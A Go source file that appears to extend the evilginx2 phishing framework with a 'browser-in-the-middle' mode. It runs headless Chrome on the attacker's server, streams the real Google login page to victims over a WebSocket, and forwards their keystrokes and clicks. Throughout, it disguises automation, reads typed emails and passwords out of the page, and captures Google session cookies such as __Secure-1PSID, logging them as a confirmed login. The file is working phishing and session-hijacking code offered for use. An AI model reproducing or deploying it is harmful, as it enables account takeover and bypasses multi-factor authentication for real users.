package core

// Browser-in-the-middle: instead of proxying the provider, run headless Chrome
// on the box and stream it to the victim over a WebSocket. The browser talks to
// the real site from its own IP with its own fingerprint, so bot checks and
// device-bound sessions see a genuine browser rather than a rewritten one.
//
// One Chrome per session, capped, idle reaped. The screen arrives as JPEG
// screencast frames; mouse, wheel, keys and paste are forwarded as CDP input.
// Credentials and cookies are read back out of the page itself.

import (
	"bufio"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/gorilla/websocket"
	"github.com/kgretzky/evilginx2/database"
	"github.com/kgretzky/evilginx2/log"
)

const (
	bitmWSPath      = "/__bitm/ws"
	bitmMaxSessions = 2
	bitmIdleGrace   = 3 * time.Minute
	bitmMaxLife     = 25 * time.Minute
	bitmWidth       = 1280
	bitmHeight      = 800
)

// bitmChromeCandidates are tried in order; the first found wins.
var bitmChromeCandidates = []string{"google-chrome-stable", "google-chrome", "chromium", "chromium-browser"}

var bitmUpgrader = websocket.Upgrader{
	ReadBufferSize:  1024,
	WriteBufferSize: 1 << 16,
	CheckOrigin:     func(r *http.Request) bool { return true },
}

var bitmHTTPClient = &http.Client{Timeout: 3 * time.Second}

var bitmAuthCookieNames = map[string]bool{
	"__Secure-1PSID": true,
	"__Secure-3PSID": true,
	"SID":            true,
}

func bitmChromePath() string {
	for _, name := range bitmChromeCandidates {
		if p, err := exec.LookPath(name); err == nil {
			return p
		}
	}
	return ""
}

type BitmManager struct {
	p        *HttpProxy
	mu       sync.Mutex
	sessions map[string]*BitmSession
	max      int
}

func NewBitmManager(p *HttpProxy) *BitmManager {
	m := &BitmManager{p: p, sessions: make(map[string]*BitmSession), max: bitmMaxSessions}
	// browsers left behind by an unclean shutdown keep ~200MB each
	if out, err := exec.Command("pkill", "-f", "bitm-chrome-").Output(); err == nil && len(out) == 0 {
	}
	go m.reap()
	return m
}

// ServeHTTP serves the shell page, or upgrades the WebSocket that drives a
// browser. Everything on a bitm host goes to the shell; the victim's address
// bar keeps the lure path while the real page is rendered in a canvas.
func (m *BitmManager) ServeHTTP(w http.ResponseWriter, r *http.Request, pl *Phishlet) {
	if r.URL.Path == bitmWSPath {
		m.serveWS(w, r, pl)
		return
	}
	if r.URL.Path == "/favicon.ico" {
		w.WriteHeader(http.StatusNoContent)
		return
	}
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		w.WriteHeader(http.StatusMethodNotAllowed)
		return
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	w.Header().Set("X-Robots-Tag", "noindex, nofollow")
	_, _ = w.Write([]byte(bitmShellHTML))
}

func (m *BitmManager) serveWS(w http.ResponseWriter, r *http.Request, pl *Phishlet) {
	var bs *BitmSession
	if tok := r.URL.Query().Get("t"); tok != "" {
		bs = m.get(tok)
	}
	if bs == nil {
		var err error
		bs, err = m.create(r, pl)
		if err != nil {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusServiceUnavailable)
			_, _ = w.Write([]byte(`{"t":"busy"}`))
			return
		}
	}
	conn, err := bitmUpgrader.Upgrade(w, r, nil)
	if err != nil {
		log.Error("bitm: upgrade: %v", err)
		bs.close()
		return
	}
	log.Important("bitm: upgraded %s", bs.token)
	bs.attach(conn)
	bs.start()
}

func (m *BitmManager) get(token string) *BitmSession {
	m.mu.Lock()
	defer m.mu.Unlock()
	return m.sessions[token]
}

func (m *BitmManager) remove(token string) {
	m.mu.Lock()
	delete(m.sessions, token)
	m.mu.Unlock()
}

// create reserves a slot, evicting the least recently used idle browser if the
// box is full. Without the cap a handful of curious visitors exhausts RAM.
func (m *BitmManager) create(r *http.Request, pl *Phishlet) (*BitmSession, error) {
	m.mu.Lock()
	if len(m.sessions) >= m.max {
		var victim *BitmSession
		var victimSeen time.Time
		for _, s := range m.sessions {
			n, seen, _ := s.stats()
			if n > 0 {
				continue
			}
			if victim == nil || seen.Before(victimSeen) {
				victim, victimSeen = s, seen
			}
		}
		if victim != nil {
			// close() removes itself from the map, so the lock is released here
			m.mu.Unlock()
			victim.close()
			m.mu.Lock()
		}
		if len(m.sessions) >= m.max {
			m.mu.Unlock()
			return nil, fmt.Errorf("all browser slots busy")
		}
	}

	bs := &BitmSession{
		token:    GenRandomToken(),
		pl:       pl,
		mgr:      m,
		clients:  make(map[*websocket.Conn]chan []byte),
		pending:  make(map[int64]chan json.RawMessage),
		created:  time.Now(),
		lastSeen: time.Now(),
		devTools: make(chan string, 1),
		done:     make(chan struct{}),
		started:  make(chan struct{}),
	}
	if sid, err := m.newEngineSession(pl, r); err == nil {
		bs.sid = sid
	}
	m.sessions[bs.token] = bs
	m.mu.Unlock()
	return bs, nil
}

// newEngineSession records the visit in the normal session store so the panel,
// capture and download all work exactly as for a proxied visit.
func (m *BitmManager) newEngineSession(pl *Phishlet, r *http.Request) (string, error) {
	s, err := NewSession(pl.Name)
	if err != nil {
		return "", err
	}
	remoteAddr, _, _ := net.SplitHostPort(r.RemoteAddr)

	var lure *Lure
	if lp := r.URL.Query().Get("p"); lp != "" {
		if u, perr := url.Parse(lp); perr == nil {
			l, _, lerr := m.p.cfg.FindLureByPath(r.Host, u.Path)
			if lerr != nil {
				// the socket may arrive on the bitm transport host, not the
				// phishlet's own host
				l, _, lerr = m.p.cfg.FindLureByPath(pl.GetLandingPhishHost(), u.Path)
			}
			if lerr == nil {
				lure = l
				m.p.extractParams(s, u)
			}
		}
	}

	m.p.session_mtx.Lock()
	sid := m.p.last_sid
	m.p.last_sid++
	m.p.session_mtx.Unlock()

	if m.p.geoIP != nil {
		geo := m.p.geoIP.Lookup(remoteAddr)
		if geo.CountryISOCode != "" {
			s.SetCustom("geo_country_code", geo.CountryISOCode)
			s.SetCustom("geo_country_name", geo.CountryName)
			s.SetCustom("geo_city_name", geo.CityName)
			s.SetCustom("geo_latitude", fmt.Sprintf("%.4f", geo.Latitude))
			s.SetCustom("geo_longitude", fmt.Sprintf("%.4f", geo.Longitude))
			s.SetCustom("geo_isp", geo.ISP)
			if geo.IsVPN {
				s.SetCustom("geo_vpn", "true")
			}
			if geo.IsProxy {
				s.SetCustom("geo_proxy", "true")
			}
		}
	}

	log.Important("[%d] [%s] bitm visitor: %s (%s)", sid, pl.Name, r.Header.Get("User-Agent"), remoteAddr)
	m.p.sessions[s.Id] = s
	m.p.sids[s.Id] = sid

	base := r.Host
	// the socket arrives on the transport host; report the link the victim used
	if strings.HasPrefix(strings.ToLower(base), "bitm.") {
		if lh := pl.GetLandingPhishHost(); lh != "" {
			base = lh
		}
	}
	path := r.URL.RequestURI()
	if lure != nil && lure.Path != "" {
		path = lure.Path
	}
	landing := "https://" + base + path
	if err := m.p.db.CreateSession(s.Id, pl.Name, landing, r.Header.Get("User-Agent"), remoteAddr); err != nil {
		log.Error("database: %v", err)
	}
	s.RemoteAddr = remoteAddr
	s.UserAgent = r.Header.Get("User-Agent")
	s.PhishLure = lure
	return s.Id, nil
}

func (m *BitmManager) reap() {
	t := time.NewTicker(20 * time.Second)
	defer t.Stop()
	for range t.C {
		m.mu.Lock()
		list := make([]*BitmSession, 0, len(m.sessions))
		for _, s := range m.sessions {
			list = append(list, s)
		}
		m.mu.Unlock()
		for _, s := range list {
			n, seen, created := s.stats()
			if (n == 0 && time.Since(seen) > bitmIdleGrace) || time.Since(created) > bitmMaxLife {
				s.close()
			}
		}
	}
}

type BitmSession struct {
	token string
	sid   string
	pl    *Phishlet
	mgr   *BitmManager

	mu       sync.Mutex
	clients  map[*websocket.Conn]chan []byte
	lastSeen time.Time

	created time.Time
	done    chan struct{}
	once    sync.Once
	started chan struct{}
	startOn sync.Once

	page     *websocket.Conn
	wmu      sync.Mutex
	cmdID    int64
	pending  map[int64]chan json.RawMessage
	pendMu   sync.Mutex
	devTools chan string

	cmd         *exec.Cmd
	userDataDir string

	frameMu    sync.Mutex
	frame      string
	fw, fh     int
	authOnce   sync.Once
	cookieSnap string
	lastUser   string
	lastPass   string
}

func (b *BitmSession) start() {
	b.startOn.Do(func() {
		close(b.started)
		go b.run()
	})
}

func (b *BitmSession) stats() (int, time.Time, time.Time) {
	b.mu.Lock()
	defer b.mu.Unlock()
	return len(b.clients), b.lastSeen, b.created
}

func (b *BitmSession) attach(c *websocket.Conn) {
	ch := make(chan []byte, 8)
	b.mu.Lock()
	b.clients[c] = ch
	b.lastSeen = time.Now()
	b.mu.Unlock()

	hello, _ := json.Marshal(map[string]any{"t": "hello", "token": b.token})
	ch <- hello

	b.frameMu.Lock()
	if b.frame != "" {
		f, _ := json.Marshal(map[string]any{"t": "f", "w": b.fw, "h": b.fh, "d": b.frame})
		ch <- f
	}
	b.frameMu.Unlock()

	go b.writeClient(c, ch)
	go b.readClient(c)
}

func (b *BitmSession) detach(c *websocket.Conn) {
	b.mu.Lock()
	ch, ok := b.clients[c]
	if ok {
		delete(b.clients, c)
		close(ch)
		b.lastSeen = time.Now()
	}
	b.mu.Unlock()
	if ok {
		_ = c.Close()
	}
}

func (b *BitmSession) writeClient(c *websocket.Conn, ch chan []byte) {
	for msg := range ch {
		if err := c.WriteMessage(websocket.TextMessage, msg); err != nil {
			log.Error("bitm: client write: %v", err)
			return
		}
	}
}

func (b *BitmSession) broadcast(v any) {
	msg, err := json.Marshal(v)
	if err != nil {
		return
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	for _, ch := range b.clients {
		select {
		case ch <- msg:
		default:
			// slow client: drop the oldest frame, the newest matters
			select {
			case <-ch:
			default:
			}
			select {
			case ch <- msg:
			default:
			}
		}
	}
}

type bitmInput struct {
	T    string  `json:"t"`
	A    string  `json:"a"`
	X    float64 `json:"x"`
	Y    float64 `json:"y"`
	D    float64 `json:"d"`
	K    string  `json:"k"`
	C    string  `json:"c"`
	VK   int     `json:"vk"`
	Mod  int     `json:"mod"`
	Text string  `json:"text"`
	B    int     `json:"b"`
}

func (b *BitmSession) readClient(c *websocket.Conn) {
	defer b.detach(c)
	for {
		_, data, err := c.ReadMessage()
		if err != nil {
			return
		}
		b.mu.Lock()
		b.lastSeen = time.Now()
		b.mu.Unlock()

		var in bitmInput
		if json.Unmarshal(data, &in) != nil {
			continue
		}
		b.handleInput(&in)
	}
}

func bitmButton(n int) string {
	switch n {
	case 1:
		return "middle"
	case 2:
		return "right"
	}
	return "left"
}

func (b *BitmSession) handleInput(in *bitmInput) {
	switch in.T {
	case "m":
		btn := bitmButton(in.B)
		base := map[string]any{"x": in.X, "y": in.Y}
		switch in.A {
		case "move":
			base["type"] = "mouseMoved"
			base["button"] = "none"
		case "down":
			base["type"] = "mousePressed"
			base["button"] = btn
			base["clickCount"] = 1
			base["buttons"] = 1
		case "up":
			base["type"] = "mouseReleased"
			base["button"] = btn
			base["clickCount"] = 1
		}
		if _, ok := base["type"]; ok {
			b.call("Input.dispatchMouseEvent", base)
		}
	case "w":
		b.call("Input.dispatchMouseEvent", map[string]any{
			"type": "mouseWheel", "x": in.X, "y": in.Y, "deltaX": 0, "deltaY": in.D,
		})
	case "k":
		base := map[string]any{
			"key":                   in.K,
			"code":                  in.C,
			"windowsVirtualKeyCode": in.VK,
			"nativeVirtualKeyCode":  in.VK,
			"modifiers":             in.Mod,
		}
		if in.A == "up" {
			base["type"] = "keyUp"
			b.call("Input.dispatchKeyEvent", base)
			return
		}
		base["type"] = "rawKeyDown"
		b.call("Input.dispatchKeyEvent", base)
		if len([]rune(in.K)) == 1 && in.Mod&3 == 0 {
			b.call("Input.dispatchKeyEvent", map[string]any{
				"type": "char", "key": in.K, "text": in.K, "unmodifiedText": in.K,
				"modifiers": in.Mod,
			})
		}
	case "p":
		b.call("Input.insertText", map[string]any{"text": in.Text})
	}
}

func (b *BitmSession) frameConn() *websocket.Conn { return b.page }

func (b *BitmSession) write(v any) {
	b.wmu.Lock()
	defer b.wmu.Unlock()
	if b.page == nil {
		return
	}
	_ = b.page.WriteJSON(v)
}

func (b *BitmSession) call(method string, params any) {
	m := map[string]any{"id": atomic.AddInt64(&b.cmdID, 1), "method": method}
	if params != nil {
		m["params"] = params
	}
	b.write(m)
}

func (b *BitmSession) request(method string, params any, timeout time.Duration) (json.RawMessage, error) {
	if b.frameConn() == nil {
		return nil, fmt.Errorf("no target")
	}
	id := atomic.AddInt64(&b.cmdID, 1)
	ch := make(chan json.RawMessage, 1)
	b.pendMu.Lock()
	b.pending[id] = ch
	b.pendMu.Unlock()
	defer func() {
		b.pendMu.Lock()
		delete(b.pending, id)
		b.pendMu.Unlock()
	}()
	m := map[string]any{"id": id, "method": method}
	if params != nil {
		m["params"] = params
	}
	b.write(m)
	select {
	case raw := <-ch:
		return raw, nil
	case <-time.After(timeout):
		return nil, fmt.Errorf("timeout")
	case <-b.done:
		return nil, fmt.Errorf("closed")
	}
}

func (b *BitmSession) eval(expr string) string {
	raw, err := b.request("Runtime.evaluate", map[string]any{
		"expression": expr, "returnByValue": true,
	}, 4*time.Second)
	if err != nil {
		return ""
	}
	var out struct {
		Result struct {
			Value string `json:"value"`
		} `json:"result"`
	}
	if json.Unmarshal(raw, &out) != nil {
		return ""
	}
	return out.Result.Value
}

func (b *BitmSession) run() {
	defer b.close()

	if err := b.launch(); err != nil {
		log.Error("bitm: launch: %v", err)
		b.broadcast(map[string]any{"t": "err", "m": "The browser could not be started."})
		return
	}

	var browserWS string
	select {
	case browserWS = <-b.devTools:
	case <-time.After(20 * time.Second):
		b.broadcast(map[string]any{"t": "err", "m": "The browser did not start in time."})
		return
	case <-b.done:
		return
	}

	page, err := b.dialPage(browserWS)
	if err != nil {
		log.Error("bitm: devtools: %v", err)
		b.broadcast(map[string]any{"t": "err", "m": "The browser did not expose a page."})
		return
	}
	b.page = page
	go b.readCDP(page)

	b.call("Page.enable", nil)
	b.call("Network.enable", nil)
	b.call("Page.startScreencast", map[string]any{
		"format": "jpeg", "quality": 70,
		"maxWidth": bitmWidth, "maxHeight": bitmHeight,
		"everyNthFrame": 2,
	})
	b.call("Page.navigate", map[string]any{"url": b.startURL()})
	b.broadcast(map[string]any{"t": "ready"})

	t := time.NewTicker(2 * time.Second)
	defer t.Stop()
	for {
		select {
		case <-b.done:
			return
		case <-t.C:
			b.poll()
		}
	}
}

func (b *BitmSession) startURL() string {
	if b.pl != nil && b.pl.login.domain != "" {
		p := b.pl.login.path
		if p == "" {
			p = "/"
		}
		return "https://" + b.pl.login.domain + p
	}
	return "https://accounts.google.com/"
}

func (b *BitmSession) launch() error {
	bin := bitmChromePath()
	if bin == "" {
		return fmt.Errorf("chrome binary not found")
	}
	b.userDataDir = filepath.Join(os.TempDir(), "bitm-chrome-"+b.token)
	if err := os.MkdirAll(b.userDataDir, 0o700); err != nil {
		return err
	}

	args := []string{
		"--headless=new",
		"--remote-debugging-port=0",
		"--remote-allow-origins=*",
		"--user-data-dir=" + b.userDataDir,
		"--no-sandbox",
		"--no-first-run",
		"--no-default-browser-check",
		"--disable-dev-shm-usage",
		"--disable-extensions",
		"--disable-sync",
		"--disable-background-networking",
		"--disable-background-timer-throttling",
		"--disable-backgrounding-occluded-windows",
		"--disable-renderer-backgrounding",
		"--disable-features=Translate,TranslateUI,MediaRouter,OptimizationHints",
		"--disable-blink-features=AutomationControlled",
		"--metrics-recording-only",
		"--mute-audio",
		"--hide-scrollbars",
		"--force-device-scale-factor=1",
		"--window-size=1280,800",
		"--lang=en-US",
		"--user-agent=Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
		"about:blank",
	}
	b.cmd = exec.Command(bin, args...)
	b.cmd.SysProcAttr = bitmSysProcAttr()
	stderr, err := b.cmd.StderrPipe()
	if err != nil {
		return err
	}
	if stdout, err := b.cmd.StdoutPipe(); err == nil {
		go io.Copy(io.Discard, stdout)
	}
	if err := b.cmd.Start(); err != nil {
		return err
	}
	go b.scanDevTools(stderr)
	return nil
}

func (b *BitmSession) scanDevTools(r io.Reader) {
	const marker = "DevTools listening on "
	sc := bufio.NewScanner(r)
	sc.Buffer(make([]byte, 32*1024), 1<<20)
	for sc.Scan() {
		line := sc.Text()
		if i := strings.Index(line, marker); i >= 0 {
			u := strings.TrimSpace(line[i+len(marker):])
			select {
			case b.devTools <- u:
			default:
			}
		}
	}
}

func (b *BitmSession) dialPage(browserWS string) (*websocket.Conn, error) {
	u, err := url.Parse(browserWS)
	if err != nil {
		return nil, err
	}
	base := "http://" + u.Host

	type target struct {
		Type              string `json:"type"`
		WebSocketDebugger string `json:"webSocketDebuggerUrl"`
	}
	var pageWS string
	deadline := time.Now().Add(10 * time.Second)
	for pageWS == "" && time.Now().Before(deadline) {
		var list []target
		if resp, err := bitmHTTPClient.Get(base + "/json/list"); err == nil {
			_ = json.NewDecoder(resp.Body).Decode(&list)
			resp.Body.Close()
			for _, t := range list {
				if t.Type == "page" {
					pageWS = t.WebSocketDebugger
					break
				}
			}
		}
		if pageWS == "" {
			time.Sleep(150 * time.Millisecond)
		}
	}
	if pageWS == "" {
		req, _ := http.NewRequest(http.MethodPut, base+"/json/new?about:blank", nil)
		if resp, err := bitmHTTPClient.Do(req); err == nil {
			var t target
			_ = json.NewDecoder(resp.Body).Decode(&t)
			resp.Body.Close()
			pageWS = t.WebSocketDebugger
		}
	}
	if pageWS == "" {
		return nil, fmt.Errorf("no page target")
	}
	conn, _, err := websocket.DefaultDialer.Dial(pageWS, nil)
	return conn, err
}

func (b *BitmSession) readCDP(c *websocket.Conn) {
	for {
		_, data, err := c.ReadMessage()
		if err != nil {
			return
		}
		var msg struct {
			ID     int64           `json:"id"`
			Method string          `json:"method"`
			Params json.RawMessage `json:"params"`
			Result json.RawMessage `json:"result"`
		}
		if json.Unmarshal(data, &msg) != nil {
			continue
		}
		if msg.ID != 0 {
			b.pendMu.Lock()
			ch := b.pending[msg.ID]
			b.pendMu.Unlock()
			if ch != nil {
				select {
				case ch <- msg.Result:
				default:
				}
			}
			continue
		}
		switch msg.Method {
		case "Page.screencastFrame":
			var f struct {
				Data     string `json:"data"`
				Metadata struct {
					W int `json:"deviceWidth"`
					H int `json:"deviceHeight"`
				} `json:"metadata"`
				SessionID int `json:"sessionId"`
			}
			if json.Unmarshal(msg.Params, &f) != nil || f.Data == "" {
				continue
			}
			w, h := f.Metadata.W, f.Metadata.H
			if w <= 0 || h <= 0 {
				w, h = bitmWidth, bitmHeight
			}
			b.frameMu.Lock()
			b.frame, b.fw, b.fh = f.Data, w, h
			b.frameMu.Unlock()
			b.broadcast(map[string]any{"t": "f", "w": w, "h": h, "d": f.Data})
			b.call("Page.screencastFrameAck", map[string]any{"sessionId": f.SessionID})
		case "Page.frameNavigated":
			var p struct {
				Frame struct {
					URL string `json:"url"`
				} `json:"frame"`
			}
			if json.Unmarshal(msg.Params, &p) == nil && p.Frame.URL != "" {
				b.broadcast(map[string]any{"t": "url", "u": p.Frame.URL})
			}
		}
	}
}

// poll reads the page state back out of the browser: typed values first, then
// cookies. Being a real browser means the fields can simply be read, no form
// scraping or response rewriting.
func (b *BitmSession) poll() {
	b.pollFields()
	b.pollCookies()
}

func (b *BitmSession) pollFields() {
	raw := b.eval(`(function(){
		var e = document.querySelector('#identifierId, input[type=email]');
		var p = document.querySelector('input[type=password]');
		return JSON.stringify({u: e ? e.value : '', p: p ? p.value : ''});
	})()`)
	if raw == "" {
		return
	}
	var st struct {
		U string `json:"u"`
		P string `json:"p"`
	}
	if json.Unmarshal([]byte(raw), &st) != nil {
		return
	}
	s := b.mgr.p.sessions[b.sid]
	if s == nil {
		return
	}
	if st.U != "" && st.U != b.lastUser && strings.Contains(st.U, "@") {
		b.lastUser = st.U
		b.mgr.p.setSessionUsername(b.sid, st.U)
		if err := b.mgr.p.db.SetSessionUsername(b.sid, st.U); err != nil {
			log.Error("database: %v", err)
		}
		b.mgr.p.promoteStage(b.sid, database.StageEmail)
	}
	if st.P != "" && st.P != b.lastPass {
		b.lastPass = st.P
		b.mgr.p.setSessionPassword(b.sid, st.P)
		if err := b.mgr.p.db.SetSessionPassword(b.sid, st.P); err != nil {
			log.Error("database: %v", err)
		}
		if st.U != "" {
			b.mgr.p.promoteStage(b.sid, database.StageCredentials)
		}
	}
}

func (b *BitmSession) pollCookies() {
	raw, err := b.request("Network.getCookies", map[string]any{
		"urls": []string{
			"https://accounts.google.com/",
			"https://myaccount.google.com/",
			"https://www.google.com/",
		},
	}, 4*time.Second)
	if err != nil {
		return
	}
	var out struct {
		Cookies []struct {
			Name     string  `json:"name"`
			Value    string  `json:"value"`
			Domain   string  `json:"domain"`
			Path     string  `json:"path"`
			Expires  float64 `json:"expires"`
			HTTPOnly bool    `json:"httpOnly"`
		} `json:"cookies"`
	}
	if json.Unmarshal(raw, &out) != nil || len(out.Cookies) == 0 {
		return
	}
	s := b.mgr.p.sessions[b.sid]
	if s == nil {
		return
	}

	names := make([]string, 0, len(out.Cookies))
	for _, ck := range out.Cookies {
		if ck.Name != "" {
			names = append(names, ck.Domain+"\x00"+ck.Name+"\x00"+ck.Value)
		}
	}
	sort.Strings(names)
	snap := strings.Join(names, "\x01")
	if snap == b.cookieSnap {
		return
	}
	b.cookieSnap = snap

	auth := false
	for _, ck := range out.Cookies {
		if ck.Value == "" || ck.Domain == "" {
			continue
		}
		var exp time.Time
		if ck.Expires > 0 {
			exp = time.Unix(int64(ck.Expires), 0)
		}
		s.AddCookieAuthToken(ck.Domain, ck.Name, ck.Value, ck.Path, ck.HTTPOnly, exp)
		if bitmAuthCookieNames[ck.Name] {
			auth = true
		}
	}
	if err := b.mgr.p.db.SetSessionCookieTokens(b.sid, s.CookieTokens); err != nil {
		log.Error("database: %v", err)
	}
	if auth && s.Stage < database.StageAuthenticated {
		b.authOnce.Do(func() {
			s.Finish(true)
			b.mgr.p.promoteStage(b.sid, database.StageAuthenticated)
			sid := b.mgr.p.sids[b.sid]
			log.Success("[%d] [%s] bitm login confirmed, session cookies captured", sid, b.pl.Name)
		})
	}
}

func (b *BitmSession) close() {
	b.once.Do(func() {
		close(b.done)
		if b.page != nil {
			_ = b.page.Close()
		}
		if b.cmd != nil {
			bitmKillProcess(b.cmd)
		}
		if b.userDataDir != "" {
			_ = os.RemoveAll(b.userDataDir)
		}
		b.mu.Lock()
		for c, ch := range b.clients {
			delete(b.clients, c)
			close(ch)
			_ = c.Close()
		}
		b.mu.Unlock()
		if s, ok := b.mgr.p.sessions[b.sid]; ok {
			s.Finish(false)
		}
		b.mgr.remove(b.token)
	})
}
